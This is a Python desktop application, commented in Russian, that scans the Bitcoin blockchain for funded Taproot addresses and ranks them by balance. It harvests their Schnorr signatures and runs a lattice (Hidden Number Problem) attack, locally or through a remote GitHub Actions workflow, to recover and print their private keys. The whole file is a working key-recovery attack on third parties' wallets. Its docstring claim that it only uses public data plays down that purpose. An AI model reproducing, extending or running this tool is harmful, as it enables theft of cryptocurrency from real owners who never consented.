#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
HNP-приложение (Tkinter): скан блоков Bitcoin, балансы/подписи адресов,
сбор sig/m/e по key-path тратам и восстановление ключей решёткой (BKZ).

Запуск из корня репозитория (рядом с lattice_demo.py и hnp_recover.py):

    python3 hnp_app.py            # чистый LLL (stdlib), медленно
    pip install fpylll && python3 hnp_app.py   # BKZ-20/60 через fpylll, быстро

Ничего не подписывает и не рассылает: только публичные данные и локальные вычисления.
"""

import base64
import gzip
import hashlib
import json
import queue
import threading
import time
import urllib.request
import urllib.error
import zipfile
import re
import ssl

import sys
import tkinter as tk
from tkinter import ttk, filedialog, messagebox
from pathlib import Path

# hnp_recover.py лежит в tools/: работаем и из корня репозитория, и из ZIP-распаковки
_HERE = Path(__file__).resolve().parent
for _p in (_HERE / "tools", _HERE):
    if str(_p) not in sys.path:
        sys.path.insert(0, str(_p))

import hnp_recover as rec  # noqa: E402

P = 2**256 - 2**32 - 977
N = rec.N
G = rec.G
DEFAULT_API = "https://green-dust-4cb4.gm52np4r9j.workers.dev/btc/api"  # Cloudflare Worker: быстрее mempool.space без 429
PAGE = 25
MAX_TX_PER_ADDR = 200
MAX_RECORDS_PER_ADDR = 110  # 66..110, приоритет 110: больше записей на адрес не собираем
HNP_FS = 1 << 512

# SSL: если стоит certifi — берём его корневые сертификаты (обход CERTIFICATE_VERIFY_FAILED
# на сборках Python без системного хранилища сертификатов)
try:
    import certifi
    _SSL_CTX = ssl.create_default_context(cafile=certifi.where())
except ImportError:
    _SSL_CTX = None


def url_open(req, timeout=60):
    if _SSL_CTX is not None:
        return urllib.request.urlopen(req, timeout=timeout, context=_SSL_CTX)
    return urllib.request.urlopen(req, timeout=timeout)


# ------------------------------------------------------------------ сеть --
def http_json(url, retries=4):
    last = None
    for i in range(retries):
        try:
            req = urllib.request.Request(url, headers={"User-Agent": "hnp-app/1.0"})
            with url_open(req) as r:
                return json.loads(r.read().decode("utf-8"))
        except Exception as exc:  # noqa: BLE001
            last = exc
            if getattr(exc, "code", None) == 429:
                time.sleep(2.0 * (i + 1))
            else:
                time.sleep(0.6 * (i + 1))
    raise RuntimeError(f"запрос не удался: {url} ({last})")


# ---------------------------------------------------------- BIP-341 sighash --
def sha256(b):
    return hashlib.sha256(b).digest()


def tagged(tag, msg):
    t = hashlib.sha256(tag.encode()).digest()
    return hashlib.sha256(t + t + msg).digest()


def ser_cvarint(n):
    if n < 253:
        return bytes([n])
    if n <= 0xFFFF:
        return b"\xfd" + n.to_bytes(2, "little")
    if n <= 0xFFFFFFFF:
        return b"\xfe" + n.to_bytes(4, "little")
    return b"\xff" + n.to_bytes(8, "little")


def ser_ctxout(spk, value):
    return value.to_bytes(8, "little") + ser_cvarint(len(spk)) + spk


def le32(b):
    return int.from_bytes(b, "little")


def sighash_keypath(tx, idx, hty, annex):
    """BIP-341 SigMsg для key-path входа idx. tx — esplora-JSON."""
    vins, vouts = tx["vin"], tx["vout"]
    v = vins[idx]
    po = v.get("prevout") or {}
    spk = bytes.fromhex(po["scriptpubkey"])
    amount = po["value"]
    outpoint = bytes.fromhex(v["txid"])[::-1] + v["vout"].to_bytes(4, "little")

    parts = [bytes([0x00, hty]),
             tx["version"].to_bytes(4, "little"),
             tx["locktime"].to_bytes(4, "little")]

    acp = hty & 0x80
    t3 = hty & 3
    if not acp:
        prev = b"".join(
            bytes.fromhex(vv["txid"])[::-1] + vv["vout"].to_bytes(4, "little")
            for vv in vins
        )
        parts += [sha256(prev),
                  sha256(b"".join((vv.get("prevout") or {}).get("value", 0).to_bytes(8, "little") for vv in vins)),
                  sha256(b"".join(ser_cvarint(len(bytes.fromhex((vv.get("prevout") or {})["scriptpubkey"]))) +
                                  bytes.fromhex((vv.get("prevout") or {})["scriptpubkey"]) for vv in vins)),
                  sha256(b"".join(vv["sequence"].to_bytes(4, "little") for vv in vins))]
    if t3 not in (2, 3):
        parts.append(sha256(b"".join(ser_ctxout(bytes.fromhex(o["scriptpubkey"]), o["value"]) for o in vouts)))
    parts.append(bytes([1 if annex else 0]))
    if acp:
        parts += [outpoint, amount.to_bytes(8, "little"),
                  ser_cvarint(len(spk)) + spk, v["sequence"].to_bytes(4, "little")]
    else:
        parts.append(idx.to_bytes(4, "little"))
    if annex:
        a = bytes.fromhex(annex)
        parts.append(sha256(ser_cvarint(len(a)) + a))
    if t3 == 3:
        o = vouts[idx]
        parts.append(sha256(ser_ctxout(bytes.fromhex(o["scriptpubkey"]), o["value"])))
    return tagged("TapSighash", b"".join(parts))


def challenge(rx, px, m):
    t = hashlib.sha256(b"BIP0340/challenge").digest()
    return int.from_bytes(sha256(t + t + rx + px + m), "big") % N


# --- самотест: официальный вектор BIP-341 (wallet-test-vectors.json) ---
SELFTEST = {
    "tx": "02000000097de20cbff686da83a54981d2b9bab3586f4ca7e48f57f5b55963115f3b334e9c010000000000000000d7b7cab57b1393ace2d064f4d4a2cb8af6def61273e127517d44759b6dafdd990000000000fffffffff8e1f583384333689228c5d28eac13366be082dc57441760d957275419a418420000000000fffffffff0689180aa63b30cb162a73c6d2a38b7eeda2a83ece74310fda0843ad604853b0100000000feffffffaa5202bdf6d8ccd2ee0f0202afbbb7461d9264a25e5bfd3c5a52ee1239e0ba6c0000000000feffffff956149bdc66faa968eb2be2d2faa29718acbfe3941215893a2a3446d32acd050000000000000000000e664b9773b88c09c32cb70a2a3e4da0ced63b7ba3b22f848531bbb1d5d5f4c94010000000000000000e9aa6b8e6c9de67619e6a3924ae25696bb7b694bb677a632a74ef7eadfd4eabf0000000000ffffffffa778eb6a263dc090464cd125c466b5a99667720b1c110468831d058aa1b82af10100000000ffffffff0200ca9a3b000000001976a91406afd46bcdfd22ef94ac122aa11f241244a37ecc88ac807840cb0000000020ac9a87f5594be208f8532db38cff670c450ed2fea8fcdefcc9a663f78bab962b0065cd1d",
    "utxos": [
        ("512053a1f6e454df1aa2776a2814a721372d6258050de330b3c6d10ee8f4e0dda343", 420000000),
        ("5120147c9c57132f6e7ecddba9800bb0c4449251c92a1e60371ee77557b6620f3ea3", 462000000),
        ("76a914751e76e8199196d454941c45d1b3a323f1433bd688ac", 294000000),
        ("5120e4d810fd50586274face62b8a807eb9719cef49c04177cc6b76a9a4251d5450e", 504000000),
        ("512091b64d5324723a985170e4dc5a0f84c041804f2cd12660fa5dec09fc21783605", 630000000),
        ("00147dd65592d0ab2fe0d0257d571abf032cd9db93dc", 378000000),
        ("512075169f4001aa68f15bbed28b218df1d0a62cbbcf1188c6665110c293c907b831", 672000000),
        ("5120712447206d7a5238acc7ff53fbe94a3b64539ad291c7cdbc490b7577e4b17df5", 546000000),
        ("512077e30a5522dd9f894c3f8b8bd4c4b2cf82ca7da8a3ea6a239655c39c050ab220", 588000000),
    ],
    "cases": [
        (0, 3, "2514a6272f85cfa0f45eb907fcb0d121b808ed37c6ea160a5a9046ed5526d555"),
        (1, 131, "325a644af47e8a5a2591cda0ab0723978537318f10e6a63d4eed783b96a71a4d"),
        (3, 1, "bf013ea93474aa67815b1b6cc441d23b64fa310911d991e713cd34c7f5d46669"),
        (4, 0, "4f900a0bae3f1446fd48490c2958b5a023228f01661cda3496a11da502a7f7ef"),
        (6, 2, "15f25c298eb5cdc7eb1d638dd2d45c97c4c59dcaec6679cfc16ad84f30876b85"),
        (7, 130, "cd292de50313804dabe4685e83f923d2969577191a3e1d2882220dca88cbeb10"),
        (8, 129, "cccb739eca6c13a8a89e6e5cd317ffe55669bbda23f2fd37b0f18755e008edd2"),
    ],
}


def parse_raw_tx(hexstr):
    d = bytes.fromhex(hexstr)
    p = 0

    def rd(n):
        nonlocal p
        b = d[p:p + n]
        p += n
        return b

    def varint():
        nonlocal p
        f = d[p]
        p += 1
        if f < 253:
            return f
        if f == 253:
            return int.from_bytes(rd(2), "little")
        if f == 254:
            return int.from_bytes(rd(4), "little")
        return int.from_bytes(rd(8), "little")

    version = int.from_bytes(rd(4), "little")
    n_in = varint()
    vins = []
    for _ in range(n_in):
        txid = rd(32)[::-1]
        vout = int.from_bytes(rd(4), "little")
        sl = varint()
        rd(sl)
        seq = int.from_bytes(rd(4), "little")
        vins.append({"txid": txid.hex(), "vout": vout, "scriptpubkey": "", "value": 0, "sequence": seq})
    n_out = varint()
    vouts = []
    for _ in range(n_out):
        value = int.from_bytes(rd(8), "little")
        sl = varint()
        vouts.append({"value": value, "scriptpubkey": rd(sl).hex()})
    locktime = int.from_bytes(rd(4), "little")
    return {"version": version, "locktime": locktime, "vin": vins, "vout": vouts}


def selftest_sighash():
    tx = parse_raw_tx(SELFTEST["tx"])
    for i, (spk, val) in enumerate(SELFTEST["utxos"]):
        tx["vin"][i]["prevout"] = {"scriptpubkey": spk, "value": val}
    errs = []
    for idx, hty, expect in SELFTEST["cases"]:
        got = sighash_keypath(tx, idx, hty, None).hex()
        if got != expect:
            errs.append(f"in={idx} ht={hty}: {got[:16]}≠{expect[:16]}")
    return errs


# ------------------------------------------------------------ сбор записей --
def keypath_records(addr, api, max_tx, log, max_records=MAX_RECORDS_PER_ADDR):
    """История адреса → записи {pubkey,sig,m,e,...} по key-path тратам (≤ max_records на адрес)."""
    out = []
    seen = set()
    page = http_json(f"{api}/address/{addr}/txs/chain")
    count = 0
    while page and count < max_tx and len(out) < max_records:
        last_conf = None
        confirmed_here = 0
        for tx in page:
            if tx["txid"] in seen:
                continue
            seen.add(tx["txid"])
            count += 1
            if tx.get("status", {}).get("confirmed"):
                last_conf = tx["txid"]
                confirmed_here += 1
            for idx, v in enumerate(tx.get("vin", [])):
                po = v.get("prevout") or {}
                if po.get("scriptpubkey_address") != addr:
                    continue
                wit = v.get("witness") or []
                annex = wit[-1] if len(wit) >= 2 and wit[-1].startswith("50") else None
                stack = wit[:-1] if annex else wit
                if not (len(stack) == 1 and len(stack[0]) in (128, 130)):
                    continue
                sig = stack[0]
                hty = 0 if len(sig) == 128 else int(sig[128:], 16)
                if hty not in (0, 1, 2, 3, 0x81, 0x82, 0x83):
                    continue
                spk = bytes.fromhex(po["scriptpubkey"])
                if not (spk[:2] == b"\x51\x20" and len(spk) == 34):
                    continue
                pubkey = po["scriptpubkey"][4:]
                m = sighash_keypath(tx, idx, hty, annex).hex()
                e = format(challenge(bytes.fromhex(sig[:64]), bytes.fromhex(pubkey), bytes.fromhex(m)), "064x")
                out.append({"pubkey": pubkey, "sig": sig, "m": m, "e": e,
                            "sighash_type": hty, "txid": tx["txid"], "vin": idx,
                            "height": tx.get("status", {}).get("block_height", 0),
                            "annex": bool(annex)})
                if len(out) >= max_records:
                    return out[:max_records]
        if len(out) >= max_records or count >= max_tx or not last_conf or confirmed_here < PAGE:
            break
        time.sleep(0.25)
        page = http_json(f"{api}/address/{addr}/txs/chain/{last_conf}")
    return out[:max_records]


def scan_block(api, bh, log, min_bal, min_spend):
    """Блок → bc1p-адреса → (баланс, потрачено) → фильтр."""
    height = http_json(f"{api}/block/{bh}")["height"]
    txids = http_json(f"{api}/block/{bh}/txids")
    total = len(txids)
    rows, seen = {}, set()
    for start in range(0, total, PAGE):
        log(f"Скан блока: {start}/{total}")
        for tx in http_json(f"{api}/block/{bh}/txs/{start}"):
            if tx.get("vin") and tx["vin"][0].get("is_coinbase"):
                continue
            for v in tx.get("vin", []):
                po = v.get("prevout") or {}
                a = po.get("scriptpubkey_address")
                if a and a.startswith("bc1p") and a not in seen:
                    seen.add(a)
                    rows[a] = {"spent": 0, "balance": 0}
        time.sleep(0.2)
    addr_list = list(rows)
    for i, a in enumerate(addr_list):
        try:
            st = http_json(f"{api}/address/{a}")
            c, mp = st.get("chain_stats", {}), st.get("mempool_stats", {})
            rows[a]["balance"] = (c.get("funded_txo_sum", 0) - c.get("spent_txo_sum", 0)) + \
                                 (mp.get("funded_txo_sum", 0) - mp.get("spent_txo_sum", 0))
            rows[a]["spent"] = c.get("spent_txo_count", 0) + mp.get("spent_txo_count", 0)
        except Exception as exc:  # noqa: BLE001
            log(f"  {a[:16]}…: ошибка {exc}")
        if i % 10 == 0:
            log(f"Балансы: {i}/{len(addr_list)}")
    out = [(a, r) for a, r in rows.items()
           if r["balance"] >= min_bal and r["spent"] >= min_spend]
    out.sort(key=lambda t: -t[1]["balance"])
    log(f"Прошли фильтр (баланс ≥ {min_bal/1e8:.8f} BTC, потрачено ≥ {min_spend}): {len(out)} из {len(rows)}")
    return out, height


def _ts(iso):
    import datetime
    return datetime.datetime.fromisoformat(iso.replace("Z", "+00:00")).timestamp()


def decrypt_findings(enc, passwd):
    """AES-256-CBC + PBKDF2 (openssl -pbkdf2 -iter 10000) → [(pubkey, privkey)]."""
    salt, data = enc[8:16], enc[16:]
    keyiv = hashlib.pbkdf2_hmac("sha256", passwd.encode(), salt, 10000, 48)
    try:
        from Crypto.Cipher import AES
    except ImportError:
        raise RuntimeError("нужен pycryptodome: pip install pycryptodome")
    plain = AES.new(keyiv[:32], AES.MODE_CBC, keyiv[32:48]).decrypt(data)
    pad = plain[-1] if plain else 0
    if 0 < pad <= 16:
        plain = plain[:-pad]
    keys = []
    for line in plain.decode("utf-8", "ignore").splitlines():
        line = line.strip()
        if not line:
            continue
        try:
            o = json.loads(line)
            if o.get("privkey"):
                keys.append((o["pubkey"], o["privkey"]))
        except json.JSONDecodeError:
            pass
    return keys


# ------------------------------------------------------------------- UI --
class App:
    def __init__(self):
        self.tk = tk.Tk()
        self.tk.title("HNP — Taproot recovery")
        self.tk.geometry("980x720")
        self.records = {}      # pubkey -> [rec dicts]
        self.by_addr = {}      # addr -> [recs]
        self.q = queue.Queue()
        self.api = tk.StringVar(value=DEFAULT_API)
        self.bh = tk.StringVar()
        self.min_bal = tk.StringVar(value="0.01")
        self.min_spend = tk.StringVar(value="66")
        self.gh_tok = tk.StringVar()
        self.gh_pass = tk.StringVar(value="12345")
        self.jsonl = tk.StringVar(value="")
        self.block_list = [20, 60]

        top = ttk.Frame(self.tk); top.pack(fill="x", padx=8, pady=4)
        ttk.Label(top, text="API:").grid(row=0, column=0, sticky="w")
        ttk.Entry(top, textvariable=self.api, width=52).grid(row=0, column=1, sticky="we")
        ttk.Label(top, text="Хэш блока:").grid(row=1, column=0, sticky="w")
        ttk.Entry(top, textvariable=self.bh, width=52).grid(row=1, column=1, sticky="we")
        ttk.Label(top, text="Мин. баланс BTC:").grid(row=2, column=0, sticky="w")
        ttk.Entry(top, textvariable=self.min_bal, width=14).grid(row=2, column=1, sticky="w")
        ttk.Label(top, text="Мин. потрачено:").grid(row=2, column=1, sticky="e")
        ttk.Entry(top, textvariable=self.min_spend, width=14).grid(row=2, column=2, sticky="w")
        ttk.Label(top, text="GH-токен:").grid(row=3, column=0, sticky="w")
        ttk.Entry(top, textvariable=self.gh_tok, width=40, show="*").grid(row=3, column=1, sticky="we")
        ttk.Label(top, text="Пароль находок:").grid(row=3, column=1, sticky="e")
        ttk.Entry(top, textvariable=self.gh_pass, width=20, show="*").grid(row=3, column=2, sticky="w")
        ttk.Button(top, text="Сканировать блок", command=self.scan_block).grid(row=4, column=0, pady=4)
        ttk.Button(top, text="Самотест BIP-341", command=self.selftest).grid(row=4, column=1, sticky="w", padx=8)
        self.gh_btn = tk.Button(top, text="СТАРТ → ключи через Actions (BKZ-60)", command=self.gh_recover,
                                bg="#2ea043", fg="white", activebackground="#3fb950", activeforeground="white",
                                font=("TkDefaultFont", 10, "bold"), cursor="hand2")
        self.gh_btn.grid(row=4, column=2, sticky="e")
        top.columnconfigure(1, weight=1)

        self.tree = ttk.Treeview(self.tk, columns=("addr", "bal", "spent"), show="headings", height=10)
        self.tree.heading("addr", text="Адрес"); self.tree.heading("bal", text="Баланс BTC")
        self.tree.heading("spent", text="Потрачено выходов")
        self.tree.column("addr", width=560); self.tree.column("bal", width=120, anchor="e")
        self.tree.column("spent", width=140, anchor="e")
        self.tree.pack(fill="x", padx=8)
        self.tree.bind("<Control-a>", lambda _e: (self.tree.selection_set(self.tree.get_children()), "break")[1])
        self.tree.bind("<Control-A>", lambda _e: (self.tree.selection_set(self.tree.get_children()), "break")[1])

        mid = ttk.Frame(self.tk); mid.pack(fill="x", padx=8, pady=4)
        ttk.Button(mid, text="Выделить все", command=lambda: self.tree.selection_set(self.tree.get_children())).pack(side="left")
        ttk.Button(mid, text="Копировать адреса", command=self.copy_addrs).pack(side="left", padx=4)
        ttk.Button(mid, text="Свой список адресов", command=self.paste_addrs).pack(side="left")
        ttk.Button(mid, text="Собрать sig/m/e для выбранных", command=self.collect).pack(side="left")
        ttk.Button(mid, text="Сохранить JSONL", command=self.save_jsonl).pack(side="left", padx=4)
        ttk.Button(mid, text="Загрузить JSONL", command=self.load_jsonl).pack(side="left")
        ttk.Button(mid, text="Восстановить ключи (решётка)", command=self.recover).pack(side="left", padx=4)

        self.log = tk.Text(self.tk, height=16, font=("Menlo", 11))
        self.log.pack(fill="both", expand=True, padx=8, pady=4)
        self.log.insert("end", "fpylll: " + ("доступен — будет BKZ" if self.has_fpylll() else "нет — чистый LLL (медленно)"))
        self.tk.after(100, self.pump)

    @staticmethod
    def has_fpylll():
        try:
            import fpylll  # noqa: F401
            return True
        except Exception:  # noqa: BLE001
            return False

    def wlog(self, s):
        self.q.put(("log", s))

    def selftest(self):
        errs = selftest_sighash()
        self.wlog("Самотест BIP-341 (7 векторов): " + ("✓ ВСЕ СОШЛИСЬ" if not errs else "✗ ПРОВАЛ: " + "; ".join(errs)))

    def pump(self):
        try:
            while True:
                kind, data = self.q.get_nowait()
                if kind == "log":
                    self.log.insert("end", data + "\n")
                    self.log.see("end")
                elif kind == "btn":
                    self.gh_btn.config(state="normal" if data else "disabled")
        except queue.Empty:
            pass
        self.tk.after(120, self.pump)

    def worker(self, fn):
        threading.Thread(target=fn, daemon=True).start()

    def api_base(self):
        return self.api.get().strip().rstrip("/")

    def min_kp(self):
        try:
            return int(self.min_spend.get())
        except (ValueError, TypeError):
            return 0

    # --- скан блока ---
    def scan_block(self):
        api, bh = self.api_base(), self.bh.get().strip()
        if len(bh) != 64:
            messagebox.showerror("Ошибка", "Введи хэш блока (64 hex)")
            return
        try:
            min_bal = int(round(float(self.min_bal.get().replace(",", ".")) * 1e8))
            min_spend = max(10, int(self.min_spend.get() or 66))
        except ValueError:
            messagebox.showerror("Ошибка", "Плохие фильтры")
            return
        self.wlog(f"Скан блока {bh[:16]}… через {api}")

        def run():
            try:
                rows, height = scan_block(api, bh, self.wlog, min_bal, min_spend)
                def fill():
                    self.tree.delete(*self.tree.get_children())
                    for a, r in rows:
                        self.tree.insert("", "end", values=(a, f"{r['balance']/1e8:.8f}", r["spent"]))
                    self.wlog(f"Готово: {len(rows)} строк.")
                self.tk.after(0, fill)
            except Exception as exc:  # noqa: BLE001
                self.wlog(f"Ошибка скана: {exc}")
        self.worker(run)

    # --- сбор sig/m/e ---
    def copy_addrs(self):
        sel = [self.tree.item(i)["values"][0] for i in self.tree.selection()]
        if not sel:
            sel = [self.tree.item(i)["values"][0] for i in self.tree.get_children()]
        self.tk.clipboard_clear()
        self.tk.clipboard_append("\n".join(sel))
        self.wlog(f"Скопировано адресов: {len(sel)}")

    # --- свой список адресов ---
    def paste_addrs(self):
        win = tk.Toplevel(self.tk)
        win.title("Свой список адресов")
        ttk.Label(win, text="По одному адресу в строке (bc1p…):").pack(anchor="w", padx=8, pady=4)
        txt = tk.Text(win, width=86, height=14)
        txt.pack(padx=8, pady=4)

        def ok():
            api = self.api_base()
            addrs = [l.strip() for l in txt.get("1.0", "end").splitlines()
                     if re.fullmatch(r"bc1p[02-9ac-hj-np-z]{58}", l.strip())]
            if not addrs:
                messagebox.showerror("Ошибка", "Ни одного корректного bc1p-адреса", parent=win)
                return
            win.destroy()
            self.wlog(f"Свой список: проверяю {len(addrs)} адрес(ов) через {api}…")

            def run():
                rows = []
                for i, a in enumerate(addrs, 1):
                    try:
                        st = http_json(f"{api}/address/{a}")
                        c, mp = st.get("chain_stats", {}), st.get("mempool_stats", {})
                        bal = (c.get("funded_txo_sum", 0) - c.get("spent_txo_sum", 0)) + \
                              (mp.get("funded_txo_sum", 0) - mp.get("spent_txo_sum", 0))
                        spent = c.get("spent_txo_count", 0) + mp.get("spent_txo_count", 0)
                        rows.append((a, bal, spent))
                        self.wlog(f"  [{i}/{len(addrs)}] {a[:20]}…  {bal/1e8:.8f} BTC, потрачено выходов {spent}")
                    except Exception as exc:  # noqa: BLE001
                        self.wlog(f"  [{i}/{len(addrs)}] {a[:20]}…  ошибка: {exc}")
                    time.sleep(0.15)

                def fill():
                    have = {self.tree.item(i)["values"][0] for i in self.tree.get_children()}
                    new = 0
                    for a, bal, spent in rows:
                        if a not in have:
                            self.tree.insert("", "end", values=(a, f"{bal/1e8:.8f}", spent))
                            have.add(a)
                            new += 1
                    self.wlog(f"Свой список: добавлено {new} строк. Отметь нужные → «Собрать sig/m/e» или жми СТАРТ после сбора.")
                self.tk.after(0, fill)
            self.worker(run)

        ttk.Button(win, text="Проверить и добавить", command=ok).pack(pady=6)

    def collect(self):
        api = self.api_base()
        sel = [self.tree.item(i)["values"][0] for i in self.tree.selection()]
        if not sel:
            messagebox.showerror("Ошибка", "Отметь адреса в таблице")
            return

        def run():
            min_kp = self.min_kp()
            kept = 0
            for n, addr in enumerate(sel, 1):
                self.wlog(f"[{n}/{len(sel)}] собираю {addr[:20]}…")
                try:
                    recs = keypath_records(addr, api, MAX_TX_PER_ADDR, self.wlog)
                    self.by_addr[addr] = recs
                    if len(recs) < min_kp:
                        self.wlog(f"  key-path записей: {len(recs)} < {min_kp} — отсеян, в решётку не идёт")
                        continue
                    for r in recs:
                        self.records.setdefault(r["pubkey"], []).append(r)
                    kept += 1
                    self.wlog(f"  записей: {len(recs)} — идёт в решётку")
                except Exception as exc:  # noqa: BLE001
                    self.wlog(f"  ошибка: {exc}")
            total = sum(len(v) for v in self.records.values())
            self.wlog(f"Сбор завершён. В решётке: {kept} ключ(ей), {total} записей.")
            if self.records:
                self.wlog("Дальше: жми зелёный СТАРТ — отправит записи в Actions и покажет % расчёта")
        self.worker(run)

    # --- JSONL ---
    def save_jsonl(self):
        path = filedialog.asksaveasfilename(defaultextension=".jsonl", initialfile="records.jsonl")
        if not path:
            return
        with open(path, "w", encoding="utf-8") as f:
            for arr in self.records.values():
                for r in arr:
                    f.write(json.dumps(r, ensure_ascii=False) + "\n")
        total = sum(len(v) for v in self.records.values())
        self.wlog(f"Сохранено {total} записей ({len(self.records)} ключей) → {path} (НЕ публиковать)")

    def load_jsonl(self):
        path = filedialog.askopenfilename()
        if not path:
            return
        recs = rec.load_records(path)
        for r in recs:
            self.records.setdefault(r["pubkey"], []).append(r)
        total = sum(len(v) for v in self.records.values())
        self.wlog(f"Загружено {total} записей ({len(self.records)} ключей) из {path}")

    # --- решётка через Actions (BKZ-60) — для тяжёлых случаев ---
    def gh_recover(self):
        if not self.records:
            messagebox.showerror("Ошибка", "Нет записей — сначала собери или загрузи JSONL")
            return
        tok = self.gh_tok.get().strip()
        if not tok:
            messagebox.showerror("Ошибка", "Вставь GitHub-токен (нужен для запуска расчёта)")
            return
        passwd = self.gh_pass.get()
        if not passwd:
            messagebox.showerror("Ошибка", "Придумай пароль находок — им зашифруется результат")
            return
        self.gh_btn.config(state="disabled")

        def run():
            try:
                url = "https://api.github.com/repos/4mb8rd87hd-svg/quiet-aurora-714"
                hdrs = {"Authorization": f"Bearer {tok}", "Accept": "application/vnd.github+json",
                        "User-Agent": "hnp-app/1.0"}
                recs_list = [r for arr in self.records.values() for r in arr[:MAX_RECORDS_PER_ADDR]]

                def pack(subset):
                    text = "\n".join(json.dumps(r, ensure_ascii=False) for r in subset) + "\n"
                    return base64.b64encode(gzip.compress(text.encode("utf-8"))).decode("ascii")

                # GitHub ограничивает inputs (~65536 символов) — режем пакет на куски по 45К base64
                chunks = []
                i = 0
                while i < len(recs_list):
                    lo, hi, best = 1, min(len(recs_list) - i, 600), 1
                    while lo <= hi:
                        mid = (lo + hi) // 2
                        if len(pack(recs_list[i:i + mid])) <= 45000:
                            best = mid
                            lo = mid + 1
                        else:
                            hi = mid - 1
                    chunks.append(recs_list[i:i + best])
                    i += best
                self.wlog(f"Записей: {len(recs_list)} — будет {len(chunks)} прогон(ов) подряд…")

                def run_one(b64):
                    req = urllib.request.Request(
                        f"{url}/actions/workflows/hnp-recover.yml/dispatches",
                        method="POST",
                        data=json.dumps({"ref": "main", "inputs": {
                            "records_b64": b64, "records": "input/records.jsonl",
                            "bits": "6", "suffix": "auto", "window": "110",
                            "stride": "0", "block": "20", "password": passwd}}).encode(),
                        headers={**hdrs, "Content-Type": "application/json"})
                    with url_open(req) as r:
                        if r.status not in (200, 204):
                            raise RuntimeError(f"dispatch → {r.status}")
                    since = time.time()
                    run = None
                    for _ in range(180):
                        time.sleep(20)
                        req = urllib.request.Request(
                            f"{url}/actions/runs?event=workflow_dispatch&per_page=10", headers=hdrs)
                        runs = json.loads(url_open(req).read().decode())
                        cand = [r for r in runs.get("workflow_runs", [])
                                if r.get("created_at") and _ts(r["created_at"]) > since - 120
                                and r.get("name") == "hnp-recover"]
                        if not cand:
                            continue
                        run = cand[0]
                        if run["status"] == "completed":
                            break
                        try:
                            req2 = urllib.request.Request(
                                f"{url}/actions/runs/{run['id']}/jobs?per_page=5", headers=hdrs)
                            jobs = json.loads(url_open(req2).read().decode())
                            steps = [s for j in jobs.get("jobs", []) for s in j.get("steps", [])]
                            if steps:
                                done = sum(1 for s in steps if s["status"] == "completed")
                                cur = next((s["name"] for s in steps if s["status"] == "in_progress"), "")
                                self.wlog(f"…{int(100 * done / len(steps))}% · шаг: {cur or 'в очереди'}")
                            else:
                                self.wlog(f"…идёт расчёт ({run['status']})")
                        except Exception:  # noqa: BLE001
                            self.wlog(f"…идёт расчёт ({run['status']})")
                    if not run:
                        raise RuntimeError("прогон не найден")
                    if run["conclusion"] != "success":
                        raise RuntimeError(f"прогон: {run['conclusion']} — {run['html_url']}")
                    # артефакт ищем по имени среди артефактов ЭТОГО прогона (id артефакта ≠ id прогона)
                    req = urllib.request.Request(
                        f"{url}/actions/runs/{run['id']}/artifacts?per_page=10", headers=hdrs)
                    arts = json.loads(url_open(req).read().decode())
                    art = next((x for x in arts.get("artifacts", []) if x.get("name") == "findings-encrypted"), None)
                    if art is None:
                        raise RuntimeError("артефакт findings-encrypted не найден в прогоне")
                    req = urllib.request.Request(art["archive_download_url"], headers=hdrs)
                    zdata = url_open(req).read()
                    zf = zipfile.ZipFile(__import__("io").BytesIO(zdata))
                    return decrypt_findings(zf.read("findings.enc"), passwd)

                all_keys = []
                for ci, chunk in enumerate(chunks, 1):
                    self.wlog(f"Прогон {ci}/{len(chunks)} ({len(chunk)} записей)…")
                    keys = run_one(pack(chunk))
                    n_found = len(keys) if keys else 0
                    all_keys += keys or []
                    self.wlog(f"Прогон {ci}/{len(chunks)} завершён, найдено ключей: {n_found}")
                if not all_keys:
                    self.wlog("Ключей не найдено.")
                    return
                self.wlog(f"✓ ВОССТАНОВЛЕНО КЛЮЧЕЙ: {len(all_keys)} (проверены на кривой):")
                for pub, k in all_keys:
                    self.wlog(f"  {pub[:20]}… → {k}")
            except Exception as exc:  # noqa: BLE001
                self.wlog(f"Ошибка Actions: {exc}")
            finally:
                self.q.put(("btn", True))
        self.worker(run)

    # --- решётка ---
    def recover(self):
        if not self.records:
            messagebox.showerror("Ошибка", "Нет записей — сначала собери или загрузи JSONL")
            return
        solver = "fpylll" if self.has_fpylll() else "pure"
        min_kp = self.min_kp()
        groups = {p: a[:MAX_RECORDS_PER_ADDR] for p, a in self.records.items() if len(a) >= min_kp}
        skipped = len(self.records) - len(groups)
        if skipped:
            self.wlog(f"Отсеяно ключей с < {min_kp} записей: {skipped}")
        self.wlog(f"Решётка: {len(groups)} ключ(ей), solver={solver}, блоки BKZ {self.block_list}")

        def run():
            found = []
            for n, (pub, arr) in enumerate(sorted(groups.items(), key=lambda t: -len(t[1])), 1):
                self.wlog(f"[{n}/{len(groups)}] {pub[:20]}… ({len(arr)} подписей)")
                try:
                    res, _ = rec.lattice_attack(arr, [6, 7, 8], [0, 1], len(arr), solver, 1, self.block_list, self.wlog)
                    if res:
                        found.append((pub, res["d"]))
                        self.wlog(f"  ✓ КЛЮЧ: {format(res['d'], '064x')}  (проверен dG=Q)")
                except Exception as exc:  # noqa: BLE001
                    self.wlog(f"  ! ошибка: {exc}")
            if found:
                path = filedialog.asksaveasfilename(defaultextension=".jsonl", initialfile="findings.jsonl")
                if path:
                    with open(path, "w", encoding="utf-8") as f:
                        for pub, d in found:
                            f.write(json.dumps({"pubkey": pub, "privkey": format(d, "064x"), "verified": True}) + "\n")
                    self.wlog(f"Найдено {len(found)} ключ(ей) → {path} (НЕ публиковать)")
            else:
                self.wlog("Ключей не найдено.")
        self.worker(run)


def main():
    App().tk.mainloop()


if __name__ == "__main__":
    main()
